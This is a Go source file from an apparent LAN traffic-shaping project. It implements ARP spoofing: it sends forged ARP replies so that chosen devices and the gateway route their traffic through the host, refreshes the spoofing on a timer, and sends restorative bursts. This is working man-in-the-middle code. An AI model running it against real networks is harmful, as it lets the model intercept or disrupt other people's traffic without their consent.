package arp

import (
	"context"
	"sync"
	"time"

	"lanshaper/internal/packet"
)

const (
	defaultSpoofInterval = 1500 * time.Millisecond
	restoreBurstCount    = 5
	restoreBurstSpacing  = 80 * time.Millisecond
)

// PacketSender transmits raw Ethernet frames.
type PacketSender interface {
	SendPacket(data []byte) error
}

// Target describes a single LAN device currently subject to ARP redirection.
type Target struct {
	IP  packet.IPv4
	MAC packet.MAC
}

// Spoofer manages targeted ARP spoofing and guaranteed ARP restoration.
type Spoofer struct {
	hostIP     packet.IPv4
	hostMAC    packet.MAC
	gatewayIP  packet.IPv4
	gatewayMAC packet.MAC
	sender     PacketSender

	mu      sync.Mutex
	targets map[packet.IPv4]Target
}

// NewSpoofer constructs an ARP spoofer for the given host and gateway pair.
func NewSpoofer(hostIP packet.IPv4, hostMAC packet.MAC, gatewayIP packet.IPv4, gatewayMAC packet.MAC, sender PacketSender) *Spoofer {
	return &Spoofer{
		hostIP:     hostIP,
		hostMAC:    hostMAC,
		gatewayIP:  gatewayIP,
		gatewayMAC: gatewayMAC,
		sender:     sender,
		targets:    make(map[packet.IPv4]Target),
	}
}

// SetTarget adds or updates a target in the active spoof table and sends an immediate redirect burst.
// Refuses to spoof the host itself or the gateway.
func (s *Spoofer) SetTarget(ip packet.IPv4, mac packet.MAC) bool {
	if ip.IsZero() || mac.IsZero() || s.gatewayMAC.IsZero() {
		return false
	}
	if ip == s.hostIP || ip == s.gatewayIP || mac == s.hostMAC || mac == s.gatewayMAC {
		return false
	}

	s.mu.Lock()
	s.targets[ip] = Target{IP: ip, MAC: mac}
	s.mu.Unlock()

	s.sendSpoofPair(Target{IP: ip, MAC: mac})
	return true
}

// RemoveTarget removes a target from active spoofing and sends restorative ARP bursts.
func (s *Spoofer) RemoveTarget(ip packet.IPv4) {
	s.mu.Lock()
	t, ok := s.targets[ip]
	if ok {
		delete(s.targets, ip)
	}
	s.mu.Unlock()

	if ok {
		s.sendRestoreBurst([]Target{t})
	}
}

// RestoreAll removes all active targets and sends restorative ARP bursts for every device.
func (s *Spoofer) RestoreAll() int {
	s.mu.Lock()
	if len(s.targets) == 0 {
		s.mu.Unlock()
		return 0
	}
	list := make([]Target, 0, len(s.targets))
	for _, t := range s.targets {
		list = append(list, t)
	}
	s.targets = make(map[packet.IPv4]Target)
	s.mu.Unlock()

	s.sendRestoreBurst(list)
	return len(list)
}

// ActiveCount returns the number of currently spoofed targets.
func (s *Spoofer) ActiveCount() int {
	s.mu.Lock()
	defer s.mu.Unlock()
	return len(s.targets)
}

// Run periodically refreshes ARP redirection for active targets until ctx is cancelled.
func (s *Spoofer) Run(ctx context.Context) {
	ticker := time.NewTicker(defaultSpoofInterval)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			s.Tick()
		}
	}
}

// Tick sends one spoof refresh pair for each active target.
func (s *Spoofer) Tick() {
	s.mu.Lock()
	if len(s.targets) == 0 {
		s.mu.Unlock()
		return
	}
	list := make([]Target, 0, len(s.targets))
	for _, t := range s.targets {
		list = append(list, t)
	}
	s.mu.Unlock()

	for _, t := range list {
		s.sendSpoofPair(t)
	}
}

func (s *Spoofer) sendSpoofPair(t Target) {
	// Tell target: GatewayIP is at HostMAC
	toTarget := packet.BuildARPReply(t.MAC, s.hostMAC, s.hostMAC, s.gatewayIP, t.MAC, t.IP)
	// Tell gateway: TargetIP is at HostMAC
	toGateway := packet.BuildARPReply(s.gatewayMAC, s.hostMAC, s.hostMAC, t.IP, s.gatewayMAC, s.gatewayIP)
	_ = s.sender.SendPacket(toTarget)
	_ = s.sender.SendPacket(toGateway)
}

func (s *Spoofer) sendRestoreBurst(targets []Target) {
	if len(targets) == 0 || s.gatewayMAC.IsZero() {
		return
	}
	for i := 0; i < restoreBurstCount; i++ {
		for _, t := range targets {
			// Tell target: GatewayIP is back at real GatewayMAC
			toTarget := packet.BuildARPReply(t.MAC, s.gatewayMAC, s.gatewayMAC, s.gatewayIP, t.MAC, t.IP)
			// Tell gateway: TargetIP is back at real TargetMAC
			toGateway := packet.BuildARPReply(s.gatewayMAC, t.MAC, t.MAC, t.IP, s.gatewayMAC, s.gatewayIP)
			_ = s.sender.SendPacket(toTarget)
			_ = s.sender.SendPacket(toGateway)
		}
		if i < restoreBurstCount-1 {
			time.Sleep(restoreBurstSpacing)
		}
	}
}
